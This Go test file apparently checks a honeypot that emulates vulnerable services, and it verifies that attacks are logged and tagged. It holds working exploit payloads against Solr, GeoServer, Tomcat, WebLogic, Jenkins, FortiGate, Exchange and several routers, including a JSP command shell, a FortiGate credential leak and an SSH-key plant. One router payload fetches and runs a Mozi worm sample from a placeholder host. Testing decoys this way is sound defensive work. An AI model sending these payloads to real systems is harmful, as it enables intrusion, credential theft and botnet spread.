	b.check(b.do("POST", "/nacos/v1/cs/configs?dataId=zq&group=g&content=hello", ""), 200, "true")
	b.check(b.get("/nacos/v1/cs/configs?dataId=zq&group=g"), 200, "hello")
	b.check(b.get("/nacos/v1/cs/configs?search=accurate&dataId=&group="), 200, secretsOf(b.d.Machine).DBPassword)

	b = with(t, "solr")
	core := "/solr/" + b.d.Machine.Story.Name(story.Collection, "documents")
	b.check(b.get("/solr/admin/cores?wt=json"), 200, `"status":{"`+core[6:])
	velocity := core + "/select?q=1&&wt=velocity&v.template=custom&v.template.custom=" + url.QueryEscape(`#set($x='') #set($rt=$x.class.forName('java.lang.Runtime')) #set($ex=$rt.getRuntime().exec('id')) $ex.waitFor()`)
	b.check(b.get(velocity), 500)
	b.check(b.do("POST", core+"/config", `{"update-queryresponsewriter":{"startup":"lazy","name":"velocity","class":"solr.VelocityResponseWriter","params.resource.loader.enabled":"true"}}`, j...), 200)
	b.check(b.get(velocity), 200, www)

	b = with(t, "geoserver")
	b.check(b.get("/geoserver/web/wicket/bookmarkable/org.geoserver.web.demo.MapPreviewPage"), 200, "typeName=sf%3aarchsites&amp;")
	if r := b.check(b.get("/geoserver/wfs?service=WFS&version=2.0.0&request=GetPropertyValue&typeNames=sf:archsites&valueReference="+url.QueryEscape(`exec(java.lang.Runtime.getRuntime(),'touch /tmp/zq')`)), 400, "ProcessImpl"); !slices.Contains(b.commands(r), "touch /tmp/zq") {
		t.Errorf("geoserver ran %v", b.commands(r))
	}

	b = with(t, "tomcat")
	auth := basicAuth("tomcat", "tomcat")
	war := zipOf("index.jsp", `<%@ page import="java.util.*,java.io.*"%><% Process p = Runtime.getRuntime().exec(request.getParameter("cmd")); InputStream in = p.getInputStream(); out.println(new DataInputStream(in).readLine()); %>`)
	form, h := fileForm("deployWar", "zq.war", war)
	b.check(b.do("POST", "/manager/html/upload", form, append(h, auth...)...), 200, "OK - Deployed application at context path [/zq]")
	b.check(b.get("/zq/index.jsp?cmd=id"), 200, www)
	b.check(b.do("PUT", "/manager/text/deploy?path=/zq2", war, append([]string{"Content-Type", "application/octet-stream"}, auth...)...), 200, "OK - Deployed application at context path [/zq2]")
	b.check(b.get("/manager/text/list", auth...), 200, "/zq:running:0:zq", "/zq2:running:0:zq2")
	b.check(b.get("/manager/text/undeploy?path=/zq2", auth...), 200, "OK - Undeployed")
	b.check(b.get("/zq2/index.jsp"), 404)
	b.check(b.do("PUT", "/zq3.jsp/", `<%=1234*5678%>`), 201)
	b.check(b.get("/zq3.jsp"), 200, "7006652")
	b.check(b.do("PUT", "/zq4.jsp/", `<% out.print(7*6); %>`), 201)
	b.check(b.get("/zq4.jsp"), 200, "42")

	b = with(t, "weblogic")
	r := b.check(b.get("/console/css/%252e%252e%252fconsole.portal?_nfpb=true&_pageLabel=&handle="+url.QueryEscape(`com.tangosol.coherence.mvel2.sh.ShellSession("java.lang.Runtime.getRuntime().exec('touch /tmp/zq');")`)), 200, "WLS Console", "ADMINCONSOLESESSION=")
	if !slices.Contains(b.commands(r), "touch /tmp/zq") {
		t.Errorf("weblogic ran %v", b.commands(r))
	}
	r = b.check(b.do("POST", "/wls-wsat/CoordinatorPortType", `<soapenv:Envelope><java><void class="java.lang.ProcessBuilder"><array class="java.lang.String" length="3"><void index="0"><string>/bin/bash</string></void><void index="1"><string>-c</string></void><void index="2"><string>id &gt; /tmp/a</string></void></array><void method="start"/></void></java></soapenv:Envelope>`, "Content-Type", "text/xml"), 500, "faultstring")
	if len(b.commands(r)) != 1 {
		t.Errorf("wls-wsat ran %v", b.commands(r))
	}
	b.check(b.do("POST", "/wls-wsat/CoordinatorPortType", `<java><void class="java.lang.Thread" method="currentThread"><void method="getCurrentWork"><void method="getResponse"><void method="getWriter"><void method="write"><string>zq7</string></void></void></void></void></void></java>`, "Content-Type", "text/xml"), 200, "\r\n3\r\nzq7\r\n0\r\n")
	b.check(b.do("POST", "/wls-wsat/CoordinatorPortType", `<java><class><string>org.slf4j.ext.EventData</string></class></java>`, "Content-Type", "text/xml", "cmd", "id"), 200, www)
	b.do("POST", "/wls-wsat/CoordinatorPortType", `<java><object class="java.io.PrintWriter"><string>servers/AdminServer/tmp/_WL_internal/bea_wls_internal/9j4dqk/war/zq.jsp</string><void method="println"><string><![CDATA[<%=2*21%>]]></string></void><void method="close"/></object></java>`, "Content-Type", "text/xml")
	b.check(b.get("/bea_wls_internal/zq.jsp"), 200, "42")

	b = with(t, "jenkins")
	b.check(b.get("/jenkins/script"), 403, "Authentication required")
	b.check(b.do("POST", "/jenkins/scriptText", "script="+url.QueryEscape(`println "id".execute().text`), basicAuth("admin", "admin")...), 200, www, "X-Jenkins: "+b.d.Machine.Story.Release("jenkins").Version)
	b = with(t, "grafana")
	b.check(b.get("/grafana/api/health"), 200, `"version": "`+b.d.Machine.Story.Release("grafana").Version+`"`)
}

func TestEdgeAndDevices(t *testing.T) {
	b := with(t, "fortigate")
	r := b.check(b.get("/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession"), 200, "var fgt_lang =")
	user := secretsOf(b.d.Machine).person
	pass := regexp.MustCompile(user + `\x00+([^\x00]+)\x00`).FindStringSubmatch(r.body)
	if pass == nil {
		t.Fatal("no password in the sessions")
	}
	b.check(b.do("POST", "/remote/logincheck", "ajax=1&username="+user+"&credential="+url.QueryEscape(pass[1])), 200, "ret=1")
	key := b.do("PUT", "/api/v2/cmdb/system/admin/admin", `{"ssh-public-key1":"\"ssh-rsa AAAA zq\""}`, "User-Agent", "Report Runner", "Forwarded", "for=127.0.0.1;by=127.0.0.1", "Content-Type", "application/json")
	if l := key.of(event.Login); len(l) != 1 || !strings.Contains(fmt.Sprint(l[0].Data["public_key"]), "ssh-rsa AAAA") {
		t.Errorf("the key: %+v", l)
	}

	b = with(t, "owa")
	b.check(b.get("/autodiscover/autodiscover.json?@zq.example/mapi/nspi/?&Email=autodiscover/autodiscover.json%3f@zq.example"), 200, `NT AUTHORITY\SYSTEM`)
	b.check(b.get("/owa/auth/logon.aspx"), 200, owaVersion)

	for _, c := range []struct {
		product, method, path, body, reply string
		header                             []string
	}{
		{product: "netgear", method: "GET", path: "/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=id&curpath=/&currentsetting.htm=1", reply: super},
		{product: "tbk", method: "POST", path: "/device.rsp?opt=sys&cmd=___S_O_S_T_R_E_A_MAX___&mdb=sos&mdc=id", reply: super},
		{product: "tbk", method: "GET", path: "/device.rsp?opt=user&cmd=list", reply: `"uid":"admin"`},
		{product: "vacron", method: "GET", path: "/board.cgi?cmd=id", reply: super},
		{product: "jaws", method: "GET", path: "/shell?id", reply: super},
		{product: "dlink-nas", method: "GET", path: "/cgi-bin/nas_sharing.cgi?user=messagebus&passwd=&cmd=15&system=aWQ=", reply: super},
		{product: "hnap", method: "POST", path: "/HNAP1/", body: "x", header: []string{"SOAPAction", "http://purenetworks.com/HNAP1/GetDeviceSettings/`id > /tmp/zq`"}, reply: "DIR-645"},
		{product: "luci", method: "GET", path: "/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(id+%3E+/tmp/zq)", reply: "success"},
		{product: "boa", method: "POST", path: "/boaform/admin/formPing", body: "target_addr=" + url.QueryEscape(";cd /tmp; wget http://198.51.100.9/mozi.m -O m; sh m") + "&waninf=1_INTERNET_R_VID_154"},
		{product: "gpon", method: "POST", path: "/GponForm/diag_Form?images/", body: "XWebPageName=diag&diag_action=ping&wan_conlist=0&dest_host=" + url.QueryEscape("`id`;id") + "&ipv=0"},
	} {
		b := with(t, c.product)
		r := b.do(c.method, c.path, c.body, c.header...)
		if !strings.Contains(r.raw, c.reply) || r.StatusCode >= 400 || len(b.commands(r)) == 0 && !strings.Contains(c.path, "cmd=list") {
			t.Errorf("%s: ran %q, reply %.400q", c.product, b.commands(r), r.raw)
		}
		switch c.product {
		case "boa":
			if !r.tagged("worm") || !r.tagged("command-injection") {
				t.Errorf("a worm is not labelled: %+v", r.log)
			}
		case "gpon":
			b.check(b.get("/diag.html?images/"), 200, super)
		}
	}

	b = with(t, "dlink-nas")
	b.check(b.get("/cgi-bin/nas_sharing.cgi?user=mydlinkBRionyg&passwd=YWJjMTIzNDVjYmE&cmd=15&system=aWQ="), 200, super, "<auth_state>1</auth_state>")

	b = with(t, "luci") // the shell sees the country of the request before
	for _, want := range []string{`"success":true`, super} {
		b.check(b.do("POST", "/cgi-bin/luci/;stok=/locale?form=country", "operation=write&country=$(id)", "Content-Type", "application/x-www-form-urlencoded"), 200, want)
	}
}

func FuzzSerial(f *testing.F) {
	f.Add(`O:1:"a":2:{s:1:"b";a:1:{i:0;s:2:"id";}s:1:"c";N;}`, "")
	f.Add(`a:99999999:{`, "=41=00=42=00")
	f.Fuzz(func(_ *testing.T, s, log string) {
		(&serial{s: s}).strings()
		pharOf(log)
		unseal("base64:"+strings.Repeat("A", 43)+"=", s)
		droppedPage(s)
		literal(s)
		cgiOption.FindStringSubmatch(s)
	})
}
